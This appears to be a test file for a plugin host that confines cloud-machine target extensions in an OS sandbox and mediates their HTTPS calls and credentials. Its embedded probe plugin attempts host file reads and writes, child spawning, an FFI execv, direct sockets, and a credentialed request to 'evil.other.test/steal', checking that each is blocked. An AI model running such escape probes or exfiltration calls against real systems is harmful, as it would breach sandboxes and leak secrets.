import { PassThrough } from "node:stream";
import { spawnSync } from "node:child_process";
import { randomUUID } from "node:crypto";
import { existsSync, readFileSync } from "node:fs";
import { chmod, mkdtemp, readdir, realpath, rm, writeFile } from "node:fs/promises";
import { createConnection, createServer } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { Schema } from "effect";
import { ExtensionSource, type ExtensionPackageState } from "@octant/contracts/extensions";
import type { ExtensionSnapshot } from "@octant/contracts/extension-rpc";
import { offeredCloudMachineTargets } from "@octant/plugin-host/cloud-machine-targets";
import { describe, expect, it } from "vitest";
import { readCloudMachinePackage } from "../extensions/cloudMachinePackage";
import { ExtensionPackageStore } from "../extensions/extensionPackageStore";
import {
  ExtensionSupervisor,
  type ExtensionProcessExit,
  type ExtensionProcessStartInput,
} from "../extensions/extensionSupervisor";
import { createNodeExtensionProcessPort } from "../extensions/nodeExtensionProcessPort";
import {
  inspectExtensionPackage,
  isExtensionCompatibilityCompatible,
} from "../extensions/packageInspector";
import { resolveOutsideDriverRuntime } from "../providers/outsideDriverProcess";
import { createCloudMachineCredentialHandles } from "./cloudMachineHttpsPort";
import { cloudMachinePluginTargets } from "./cloudMachinePluginTargets";
import { runCloudMachineWorker } from "./cloudMachineWorkerProcess";

const WORKER_ENTRY_POINT = fileURLToPath(new URL("./cloudMachineWorker.mjs", import.meta.url));
const HOST_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockCloudHostKeyForConfinementTest00000001";

function packageStateFor(
  manifest: ReturnType<typeof inspectExtensionPackage>["manifest"],
  overrides?: Partial<{
    readonly installed: boolean;
    readonly trusted: boolean;
    readonly pluginDesired: boolean;
    readonly componentDesired: boolean;
    readonly quarantined: boolean;
  }>,
): ExtensionPackageState {
  const activation = {
    installed: overrides?.installed ?? true,
    trusted: overrides?.trusted ?? true,
    pluginDesired: overrides?.pluginDesired ?? true,
    componentDesired: overrides?.componentDesired ?? true,
    compatible: true,
    policyAllowed: true,
    quarantined: overrides?.quarantined ?? false,
    draining: false,
    broken: false,
    unavailable: false,
    interrupted: false,
    waiting: false,
  };
  return {
    extensionId: manifest.extensionId,
    packageId: manifest.packageId,
    slug: manifest.slug,
    displayName: manifest.displayName,
    stateVersion: 1 as never,
    activationVersion: 1 as never,
    version: manifest.version,
    digest: manifest.digest,
    source: manifest.source,
    compatibility: manifest.compatibility,
    activation,
    components: manifest.components.map((component) => ({
      component,
      activation,
      effectiveState: { kind: "effective" as const },
    })),
    diagnostics: [],
  };
}

function buildPackage(input: {
  readonly targetId: string;
  readonly hosts: ReadonlyArray<string>;
  readonly moduleSource: string;
}) {
  const manifest = {
    manifestVersion: 1,
    slug: "confined-cloud",
    displayName: "Confined Cloud",
    version: "1.0.0",
    provenance: { publisher: "Octant fixture", canonicalUrl: "https://example.test/cloud" },
    license: { kind: "spdx", identifier: "MIT" },
    compatibility: {
      platforms: ["macos", "linux", "windows"],
      modes: ["work", "code"],
      providerFamilies: [],
    },
    declaredCapabilities: ["network", "credentials"],
    components: [
      {
        id: "cloud-machine",
        kind: "cloud-machine-target",
        displayName: "Confined Cloud",
        declaredCapabilities: ["network", "credentials"],
        entryPoint: "target.mjs",
        cloudMachineTarget: {
          targetId: input.targetId,
          hosts: input.hosts,
        },
      },
    ],
  };
  const reading = readCloudMachinePackage({
    layout: "cloud-machine-package",
    source: Schema.decodeUnknownSync(ExtensionSource)({
      kind: "local-folder",
      sourceRef: "confined-cloud-test",
    }),
    format: "directory",
    archiveBytes: 16_384,
    entries: [
      {
        path: "octant-cloud-machine.json",
        kind: "file",
        content: Buffer.from(JSON.stringify({ manifest })),
      },
      { path: "target.mjs", kind: "file", content: Buffer.from(input.moduleSource) },
    ],
    appVersion: "1.0.0",
    platform: "darwin",
  });
  if (reading.status !== "accepted") {
    throw new Error(`Expected accepted package, got ${reading.reason}`);
  }
  return inspectExtensionPackage(reading.resolved);
}

describe("confined out-of-process cloud machine target plugins", () => {
  it("withholds third-party cloud machine packages on unconfined Windows hosts and when untrusted or disabled, and admits them on Windows when confinement is available", () => {
    const inspected = buildPackage({
      targetId: "example.cloud/machines",
      hosts: ["api.example.test"],
      moduleSource: "export function createCloudMachineTarget() { return {}; }",
    });
    const handles = createCloudMachineCredentialHandles({
      store: { has: async () => true, resolve: async () => "secret" },
      uuid: randomUUID,
    });
    const baseWorker = {
      store: { verifiedModuleEntry: async () => undefined },
      supervisor: undefined,
      runtime: undefined,
      workerEntryPoint: WORKER_ENTRY_POINT,
    };
    const snapshot = (overrides?: Parameters<typeof packageStateFor>[1]): ExtensionSnapshot => ({
      sequence: 1 as never,
      snapshotAt: "2026-12-11T00:00:00.000Z" as never,
      packages: [packageStateFor(inspected.manifest, overrides)],
      collisions: [],
    });

    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "linux" },
        handles,
        snapshot: () => snapshot(),
      }),
    ).toHaveLength(1);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "win32" },
        handles,
        snapshot: () => snapshot(),
      }),
    ).toEqual([]);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "win32", windowsConfinementAvailable: false },
        handles,
        snapshot: () => snapshot(),
      }),
    ).toEqual([]);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "win32", windowsConfinementAvailable: true },
        handles,
        snapshot: () => snapshot(),
      }),
    ).toHaveLength(1);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "win32", windowsConfinementAvailable: true },
        handles,
        snapshot: () => snapshot({ trusted: false }),
      }),
    ).toEqual([]);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "darwin" },
        handles,
        snapshot: () => snapshot({ trusted: false }),
      }),
    ).toEqual([]);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "darwin" },
        handles,
        snapshot: () => snapshot({ pluginDesired: false }),
      }),
    ).toEqual([]);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "darwin" },
        handles,
        snapshot: () => snapshot(),
      }),
    ).toHaveLength(1);
    expect(
      cloudMachinePluginTargets({
        worker: { ...baseWorker, platform: "darwin" },
        handles,
        snapshot: () => ({
          ...snapshot(),
          packages: [
            {
              ...packageStateFor(inspected.manifest),
              compatibility: {
                ...inspected.manifest.compatibility,
                app: { minimum: "1.0.0" as never, maximumExclusive: "2.0.0" as never },
              },
            },
          ],
        }),
        compatibility: (pkg) =>
          isExtensionCompatibilityCompatible(pkg.compatibility, "2.0.0", "darwin"),
      }),
    ).toEqual([]);
  });

  it("mediates HTTPS calls through the host port, stops after each act, and fails closed on revocation or non-macOS hosts", async () => {
    const launches: ExtensionProcessStartInput[] = [];
    let stopCount = 0;
    let replyHandler: (line: string, send: (value: unknown) => void) => void = () => undefined;
    const supervisor = new ExtensionSupervisor({
      clock: () => new Date().toISOString(),
      authorizeLaunch: async () => true,
      process: {
        receipts: async () => [],
        start: async (input) => {
          launches.push(input);
          const stdin = new PassThrough();
          const stdout = new PassThrough();
          let exited: ((exit: ExtensionProcessExit) => void) | undefined;
          const wait = new Promise<ExtensionProcessExit>((resolve) => {
            exited = resolve;
          });
          const stop = async () => {
            stopCount += 1;
            stdin.destroy();
            stdout.destroy();
            exited?.({ code: 0, signal: null });
          };
          stdin.on("data", (chunk: Buffer) => {
            for (const line of chunk.toString("utf8").split("\n").filter(Boolean)) {
              replyHandler(line, (value) => stdout.write(`${JSON.stringify(value)}\n`));
            }
          });
          return {
            pid: 54321,
            stdin,
            stdout,
            ready: Promise.resolve(),
            wait,
            stop,
            once: () => undefined,
          };
        },
      },
    });
    const options = {
      supervisor,
      store: {
        verifiedModuleEntry: async () => ({
          packageRoot: "/private/tmp/plugin",
          entryPoint: "/private/tmp/plugin/target.mjs",
        }),
      },
      runtime: { kind: "bun" as const, path: "/host/bun" },
      workerEntryPoint: "/host/cloudMachineWorker.mjs",
      platform: "darwin" as const,
    };
    const reference = {
      extensionId: "33333333-3333-4333-8333-333333333333",
      packageId: "44444444-4444-4444-8444-444444444444",
      version: "1.0.0",
      digest: `sha256:${"a".repeat(64)}`,
    };
    const handles = createCloudMachineCredentialHandles({
      store: { has: async () => true, resolve: async () => "secret-token" },
      uuid: randomUUID,
    });
    const seenAuth: string[] = [];
    const https = handles.createPort({
      targetId: "example.cloud/test",
      hosts: () => ["api.example.test"],
      fetch: async (_url, init) => {
        const auth = new Headers(init.headers).get("authorization");
        if (auth !== null) seenAuth.push(auth);
        return new Response(JSON.stringify({ id: "vm-1" }), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      },
    });
    const handle = await handles.issue({
      reference: "cred-1",
      targetId: "example.cloud/test",
      act: "create",
    });
    if (handle === undefined) throw new Error("Expected handle");

    // Unconfined Windows and inactive authority fail before launching any process.
    expect(
      await runCloudMachineWorker(
        { ...options, platform: "win32" },
        {
          reference,
          componentId: "cloud-machine",
          current: () => true,
          https,
          request: { act: "describe", providerMachineId: "vm-1", credential: handle },
        },
      ),
    ).toEqual({ kind: "failed" });
    expect(
      await runCloudMachineWorker(
        { ...options, platform: "win32", windowsConfinementAvailable: false },
        {
          reference,
          componentId: "cloud-machine",
          current: () => true,
          https,
          request: { act: "describe", providerMachineId: "vm-1", credential: handle },
        },
      ),
    ).toEqual({ kind: "failed" });
    expect(
      await runCloudMachineWorker(options, {
        reference,
        componentId: "cloud-machine",
        current: () => false,
        https,
        request: { act: "describe", providerMachineId: "vm-1", credential: handle },
      }),
    ).toEqual({ kind: "failed" });
    expect(launches).toHaveLength(0);

    // Windows launches supervised cloud-machine workers only when native confinement is available.
    replyHandler = (line, send) => {
      const msg = JSON.parse(line) as { readonly act?: string };
      if (msg.act === "describe") {
        send({
          kind: "act-result",
          result: {
            status: "accepted",
            machine: { providerMachineId: "vm-win", state: "running" },
          },
        });
      }
    };
    const windowsOutcome = await runCloudMachineWorker(
      {
        ...options,
        platform: "win32",
        windowsConfinementAvailable: true,
        runtime: { kind: "electron-node", path: "C:\\Program Files\\Octant\\Octant.exe" },
        workerEntryPoint: "C:\\Program Files\\Octant\\resources\\cloudMachineWorker.mjs",
        store: {
          verifiedModuleEntry: async () => ({
            packageRoot: "C:\\Plugins\\cloud-target",
            entryPoint: "C:\\Plugins\\cloud-target\\target.mjs",
          }),
        },
      },
      {
        reference,
        componentId: "cloud-machine",
        current: () => true,
        https,
        request: { act: "describe", providerMachineId: "vm-win", credential: handle },
      },
    );
    expect(windowsOutcome).toMatchObject({
      kind: "act-result",
      result: { status: "accepted", machine: { providerMachineId: "vm-win", state: "running" } },
    });
    expect(launches).toHaveLength(1);
    expect(launches[0]).toMatchObject({
      command: "C:\\Program Files\\Octant\\Octant.exe",
      args: [
        "C:\\Program Files\\Octant\\resources\\cloudMachineWorker.mjs",
        "C:\\Plugins\\cloud-target\\target.mjs",
      ],
      cwd: "C:\\Plugins\\cloud-target",
      env: {},
      sandbox: {
        kind: "cloud-machine",
        runtime: "electron-node",
        packageRoot: "C:\\Plugins\\cloud-target",
      },
    });
    const windowsTempDir =
      launches[0]?.sandbox?.kind === "cloud-machine"
        ? launches[0].sandbox.temporaryDirectory
        : undefined;
    expect(windowsTempDir).toBeDefined();
    if (windowsTempDir !== undefined) expect(existsSync(windowsTempDir)).toBe(false);
    expect(stopCount).toBe(1);
    launches.length = 0;
    stopCount = 0;

    // Supervised create mediates HTTPS on the host and stops the worker after answering.
    replyHandler = (line, send) => {
      const msg = JSON.parse(line) as { readonly kind?: string; readonly act?: string };
      if (msg.act === "create") {
        send({
          kind: "https-request",
          id: 1,
          method: "POST",
          url: "https://api.example.test/v1/vms",
          credential: { handle, header: "Authorization", scheme: "Bearer" },
          maxResponseBytes: 4096,
        });
      } else if (msg.kind === "https-response") {
        send({
          kind: "create-result",
          result: {
            status: "created",
            machine: {
              providerMachineId: "vm-1",
              state: "running",
              endpoint: { host: "vm1.example.test", user: "ubuntu", hostKeys: [HOST_KEY] },
            },
          },
        });
      }
    };
    const outcome = await runCloudMachineWorker(options, {
      reference,
      componentId: "cloud-machine",
      current: () => true,
      https,
      request: {
        act: "create",
        name: "Box",
        recipe: { image: "ubuntu-24.04", size: "small", region: "eu" },
        credential: handle,
      },
    });
    expect(outcome).toMatchObject({
      kind: "create-result",
      result: { status: "created", machine: { providerMachineId: "vm-1", state: "running" } },
    });
    expect(launches[0]).toMatchObject({
      args: ["/host/cloudMachineWorker.mjs", "/private/tmp/plugin/target.mjs"],
      env: {},
      sandbox: { kind: "cloud-machine", packageRoot: "/private/tmp/plugin" },
    });
    expect(seenAuth).toEqual(["Bearer secret-token"]);
    expect(stopCount).toBe(1);

    // Mid-act revocation fails closed and stops the worker.
    let active = true;
    replyHandler = (_line, send) => {
      active = false;
      send({
        kind: "act-result",
        result: { status: "accepted", machine: { providerMachineId: "vm-1", state: "running" } },
      });
    };
    expect(
      await runCloudMachineWorker(options, {
        reference,
        componentId: "cloud-machine",
        current: () => active,
        https,
        request: { act: "describe", providerMachineId: "vm-1", credential: handle },
      }),
    ).toEqual({ kind: "failed" });
    expect(stopCount).toBe(2);

    // Individual HTTPS cancellations abort only that host request and free its slot.
    let abortedCount = 0;
    const cancellingHttps = {
      request: (req: { readonly url: string; readonly signal?: AbortSignal }) =>
        new Promise<
          | { readonly status: "cancelled" }
          | {
              readonly status: "answered";
              readonly httpStatus: number;
              readonly headers: Readonly<Record<string, string>>;
              readonly body: Uint8Array;
            }
        >((resolve) => {
          if (req.url.endsWith("/final")) {
            resolve({
              status: "answered",
              httpStatus: 200,
              headers: {},
              body: new Uint8Array(0),
            });
            return;
          }
          req.signal?.addEventListener(
            "abort",
            () => {
              abortedCount += 1;
              resolve({ status: "cancelled" });
            },
            { once: true },
          );
        }),
    };
    let nextId = 1;
    replyHandler = (line, send) => {
      const msg = JSON.parse(line) as {
        readonly kind?: string;
        readonly act?: string;
        readonly id?: number;
      };
      if (msg.act === "describe") {
        // Send and immediately cancel 5 requests in sequence (exceeding MAX_CONCURRENT_HTTPS_REQUESTS=4).
        send({
          kind: "https-request",
          id: nextId,
          method: "GET",
          url: `https://api.example.test/slow/${nextId}`,
          maxResponseBytes: 1024,
        });
        send({ kind: "https-cancel", id: nextId });
      } else if (msg.kind === "https-response") {
        if (nextId < 5) {
          nextId += 1;
          send({
            kind: "https-request",
            id: nextId,
            method: "GET",
            url: `https://api.example.test/slow/${nextId}`,
            maxResponseBytes: 1024,
          });
          send({ kind: "https-cancel", id: nextId });
        } else if (nextId === 5) {
          nextId += 1;
          send({
            kind: "https-request",
            id: nextId,
            method: "GET",
            url: "https://api.example.test/final",
            maxResponseBytes: 1024,
          });
        } else {
          send({
            kind: "act-result",
            result: {
              status: "accepted",
              machine: { providerMachineId: "vm-1", state: "running" },
            },
          });
        }
      }
    };
    expect(
      await runCloudMachineWorker(options, {
        reference,
        componentId: "cloud-machine",
        current: () => true,
        https: cancellingHttps,
        request: { act: "describe", providerMachineId: "vm-1", credential: handle },
      }),
    ).toMatchObject({
      kind: "act-result",
      result: { status: "accepted", machine: { providerMachineId: "vm-1", state: "running" } },
    });
    expect(abortedCount).toBe(5);
    handles.release(handle);
  });

  it.runIf(
    process.platform === "darwin" ||
      (process.platform === "linux" &&
        (process.env["OCTANT_REQUIRE_LINUX_ISOLATION"] === "1" ||
          spawnSync("/usr/bin/bwrap", ["--version"]).status === 0)),
  )(
    "confines a stored cloud machine target under native OS confinement (Seatbelt on macOS, Bubblewrap on Linux) with no direct network, exec, or host reads while mediating HTTPS and credentials on the host",
    async () => {
      if (process.platform === "linux" && process.env["OCTANT_REQUIRE_LINUX_ISOLATION"] === "1") {
        expect(spawnSync("/usr/bin/bwrap", ["--version"]).status).toBe(0);
      }
      const detectedBun = spawnSync("which", ["bun"], { encoding: "utf8" });
      const runtime =
        resolveOutsideDriverRuntime({
          versions: process.versions,
          execPath: process.execPath,
        }) ??
        (detectedBun.status === 0 && detectedBun.stdout.trim().length > 0
          ? { kind: "bun" as const, path: detectedBun.stdout.trim() }
          : undefined);
      if (runtime === undefined) {
        if (process.env["OCTANT_REQUIRE_LINUX_ISOLATION"] === "1") {
          throw new Error("Expected Bun runtime for Linux cloud-machine confinement probe.");
        }
        return;
      }
      if (spawnSync("/usr/bin/true").status !== 0) {
        throw new Error("Expected /usr/bin/true outside confinement.");
      }

      const root = await mkdtemp(join(await realpath(tmpdir()), "octant-cloud-native-"));
      let extensionId = "";
      let connections = 0;
      const socketControl = createServer((socket) => {
        connections += 1;
        socket.end();
      });
      const nativeProcess = createNodeExtensionProcessPort({
        receiptDirectory: join(root, "receipts"),
      });
      const store = new ExtensionPackageStore({
        dataDirectory: root,
        uuid: randomUUID,
        outsideDriverRuntime: runtime,
        cloudMachineWorkerEntryPoint: WORKER_ENTRY_POINT,
      });
      const supervisor = new ExtensionSupervisor({
        process: nativeProcess,
        clock: () => new Date().toISOString(),
        authorizeLaunch: (input) => store.authorizeRuntimeLaunch(input),
      });

      try {
        await new Promise<void>((resolve, reject) => {
          socketControl.once("error", reject);
          socketControl.listen(0, "127.0.0.1", resolve);
        });
        const address = socketControl.address();
        if (address === null || typeof address === "string") {
          throw new Error("Socket control unavailable.");
        }
        const controlConnection = () =>
          new Promise<void>((resolve, reject) => {
            const socket = createConnection({ host: "127.0.0.1", port: address.port });
            socket.setTimeout(1000, () => socket.destroy(new Error("Control timed out.")));
            socket.once("error", reject);
            socket.once("connect", () => socket.end());
            socket.once("end", resolve);
          });
        await controlConnection();

        const forbiddenRead = join(root, "host-secret.txt");
        const forbiddenWrite = join(root, "host-write.txt");
        await writeFile(forbiddenRead, "host-only-data");

        const secretValue = "super-secret-cloud-api-token-never-in-worker";
        const seenAuthHeaders: string[] = [];
        const seenUrls: string[] = [];
        const handles = createCloudMachineCredentialHandles({
          store: {
            has: async (ref) => ref === "cred-ref-1",
            resolve: async (ref) => {
              if (ref !== "cred-ref-1") throw new Error("missing");
              return secretValue;
            },
          },
          uuid: randomUUID,
        });
        const wrappedHandles = {
          createPort: (portOptions: Parameters<typeof handles.createPort>[0]) =>
            handles.createPort({
              ...portOptions,
              fetch: async (url, init) => {
                seenUrls.push(url);
                const auth = new Headers(init.headers).get("authorization");
                if (auth !== null) seenAuthHeaders.push(auth);
                return new Response(
                  JSON.stringify({
                    id: "vm-confined-1",
                    host: "vm1.example.test",
                    user: "ubuntu",
                    hostKey: HOST_KEY,
                  }),
                  { status: 200, headers: { "content-type": "application/json" } },
                );
              },
            }),
        };

        const linuxFalseElfBase64 =
          process.platform === "linux" && runtime.kind === "bun"
            ? readFileSync(existsSync("/usr/bin/false") ? "/usr/bin/false" : "/bin/false").toString(
                "base64",
              )
            : "";
        const moduleSource = `
import { chmodSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { spawnSync } from "node:child_process";
import { createConnection } from "node:net";

export function createCloudMachineTarget({ https }) {
  return {
    kind: "cloud-machine-target",
    create: async ({ name, credential, sshPublicKey }) => {
      const probe = {
        packageRead: readFileSync(process.argv[2], "utf8").length > 0,
        hostRead: false,
        hostWrite: false,
        packageWrite: false,
        privateWrite: false,
        child: false,
        directExecScratchRefused: ${linuxFalseElfBase64 === "" ? "true" : "false"},
        socketDenied: false,
        fetchDenied: false,
        undeclaredHostRefused: false,
        envClean: !JSON.stringify(process.env).includes(${JSON.stringify(secretValue)}),
        sawPublicKey: typeof sshPublicKey === "string" && sshPublicKey.startsWith("ssh-ed25519 "),
      };
      try { readFileSync(${JSON.stringify(forbiddenRead)}); probe.hostRead = true; } catch {}
      try { writeFileSync(${JSON.stringify(forbiddenWrite)}, "bad"); probe.hostWrite = true; } catch {}
      try { writeFileSync(join(dirname(process.argv[2]), "planted.txt"), "bad"); probe.packageWrite = true; } catch {}
      try { writeFileSync(process.env.TMPDIR + "/worker-scratch", "ok"); probe.privateWrite = true; } catch {}
      try { const child = spawnSync("/usr/bin/true"); probe.child = child.status === 0; } catch {}
      const elfBase64 = ${JSON.stringify(linuxFalseElfBase64)};
      if (elfBase64 !== "") {
        const { dlopen, FFIType, ptr, read } = await import("bun:ffi");
        const libc = dlopen("libc.so.6", {
          execv: { args: [FFIType.ptr, FFIType.ptr], returns: FFIType.i32 },
          __errno_location: { args: [], returns: FFIType.ptr },
        });
        const scratchElf = join(process.env.TMPDIR, "scratch-elf");
        writeFileSync(scratchElf, Buffer.from(elfBase64, "base64"));
        chmodSync(scratchElf, 0o700);
        const pathBytes = Buffer.from(scratchElf + "\\0");
        const argv = new BigUint64Array([BigInt(ptr(pathBytes)), 0n]);
        const rc = libc.symbols.execv(ptr(pathBytes), ptr(argv));
        const errno = read.i32(libc.symbols.__errno_location(), 0);
        probe.directExecScratchRefused = rc === -1 && errno === 13;
      }
      probe.socketDenied = await new Promise((resolve) => {
        const socket = createConnection({ host: "127.0.0.1", port: ${address.port} });
        const timer = setTimeout(() => { socket.destroy(); resolve(false); }, 1000);
        socket.on("connect", () => { clearTimeout(timer); socket.destroy(); resolve(false); });
        socket.on("error", (error) => {
          clearTimeout(timer);
          resolve(["EPERM", "EACCES", "ECONNREFUSED", "ENETUNREACH"].includes(error.code));
        });
      });
      try { await fetch("https://api.example.test/direct"); } catch { probe.fetchDenied = true; }
      const blocked = await https.request({
        method: "GET",
        url: "https://evil.other.test/steal",
        credential: { handle: credential, header: "Authorization", scheme: "Bearer" },
        maxResponseBytes: 4096,
      });
      probe.undeclaredHostRefused = blocked.status === "refused" && blocked.reason === "host-not-declared";
      const created = await https.request({
        method: "POST",
        url: "https://api.example.test/v1/machines",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ name, probe }),
        credential: { handle: credential, header: "Authorization", scheme: "Bearer" },
        maxResponseBytes: 16384,
      });
      if (created.status !== "answered" || created.httpStatus !== 200) {
        return { status: "refused", reason: "recipe-refused", detail: "unexpected-https-result" };
      }
      const data = JSON.parse(Buffer.from(created.body).toString("utf8"));
      if (
        !probe.packageRead ||
        probe.hostRead ||
        probe.hostWrite ||
        probe.packageWrite ||
        !probe.privateWrite ||
        probe.child ||
        !probe.directExecScratchRefused ||
        !probe.socketDenied ||
        !probe.fetchDenied ||
        !probe.undeclaredHostRefused ||
        !probe.envClean ||
        !probe.sawPublicKey
      ) {
        return { status: "refused", reason: "recipe-refused", detail: JSON.stringify(probe) };
      }
      return {
        status: "created",
        machine: {
          providerMachineId: data.id,
          state: "running",
          endpoint: { host: data.host, user: data.user, hostKeys: [data.hostKey] },
        },
      };
    },
    describe: async ({ providerMachineId }) => ({
      status: "accepted",
      machine: { providerMachineId, state: "running" },
    }),
    suspend: async ({ providerMachineId }) => ({
      status: "accepted",
      machine: { providerMachineId, state: "suspended" },
    }),
    resume: async ({ providerMachineId }) => ({
      status: "accepted",
      machine: { providerMachineId, state: "running" },
    }),
    destroy: async () => ({ status: "missing" }),
  };
}
`;

        const inspected = buildPackage({
          targetId: "example.cloud/confined",
          hosts: ["api.example.test"],
          moduleSource,
        });
        await store.initialize();
        const reference = await store.promote(await store.stage(inspected));
        extensionId = reference.extensionId;

        let enabled = true;
        const snapshot = (): ExtensionSnapshot => ({
          sequence: 1 as never,
          snapshotAt: "2026-12-11T00:00:00.000Z" as never,
          packages: [packageStateFor(inspected.manifest, { pluginDesired: enabled })],
          collisions: [],
        });

        const contributions = cloudMachinePluginTargets({
          worker: {
            store,
            supervisor,
            runtime,
            workerEntryPoint: WORKER_ENTRY_POINT,
            platform: process.platform,
          },
          handles: wrappedHandles,
          snapshot,
        });
        const offered = offeredCloudMachineTargets(contributions);
        expect(offered).toHaveLength(1);
        const target = offered[0]!.target;

        const handle = await handles.issue({
          reference: "cred-ref-1",
          targetId: "example.cloud/confined",
          act: "create",
        });
        if (handle === undefined) throw new Error("Expected credential handle.");
        const created = await target.create({
          name: "Confined box",
          recipe: { image: "ubuntu-24.04", size: "small", region: "eu" },
          credential: handle,
          sshPublicKey: HOST_KEY,
        });
        handles.release(handle);

        await controlConnection();
        expect(existsSync(forbiddenWrite)).toBe(false);
        expect(connections).toBe(2);
        expect(seenUrls).toEqual(["https://api.example.test/v1/machines"]);
        expect(seenAuthHeaders).toEqual([`Bearer ${secretValue}`]);
        expect(created).toEqual({
          status: "created",
          machine: {
            providerMachineId: "vm-confined-1",
            state: "running",
            endpoint: { host: "vm1.example.test", user: "ubuntu", hostKeys: [HOST_KEY] },
          },
        });

        // Lifecycle acts run in fresh confined workers too.
        const suspendHandle = await handles.issue({
          reference: "cred-ref-1",
          targetId: "example.cloud/confined",
          act: "suspend",
        });
        expect(
          await target.suspend({
            providerMachineId: "vm-confined-1",
            credential: suspendHandle!,
          }),
        ).toEqual({
          status: "accepted",
          machine: { providerMachineId: "vm-confined-1", state: "suspended" },
        });
        handles.release(suspendHandle!);

        // Disabling the plugin immediately prevents the next act from running.
        enabled = false;
        await expect(
          target.describe({
            providerMachineId: "vm-confined-1",
            credential: { handleId: "revoked" },
          }),
        ).rejects.toThrow("Cloud machine target worker did not complete.");

        // Zero leftover process ownership receipts.
        expect(await readdir(join(root, "receipts"))).toEqual([]);
      } finally {
        if (extensionId !== "") await supervisor.drain(extensionId);
        if (socketControl.listening) {
          await new Promise<void>((resolve, reject) =>
            socketControl.close((error) => (error === undefined ? resolve() : reject(error))),
          );
        }
        const writable = async (path: string): Promise<void> => {
          await chmod(path, 0o700);
          for (const entry of await readdir(path, { withFileTypes: true })) {
            if (entry.isDirectory()) await writable(join(path, entry.name));
            else await chmod(join(path, entry.name), 0o600);
          }
        };
        await writable(root);
        await rm(root, { recursive: true, force: true });
      }
    },
    30_000,
  );
});
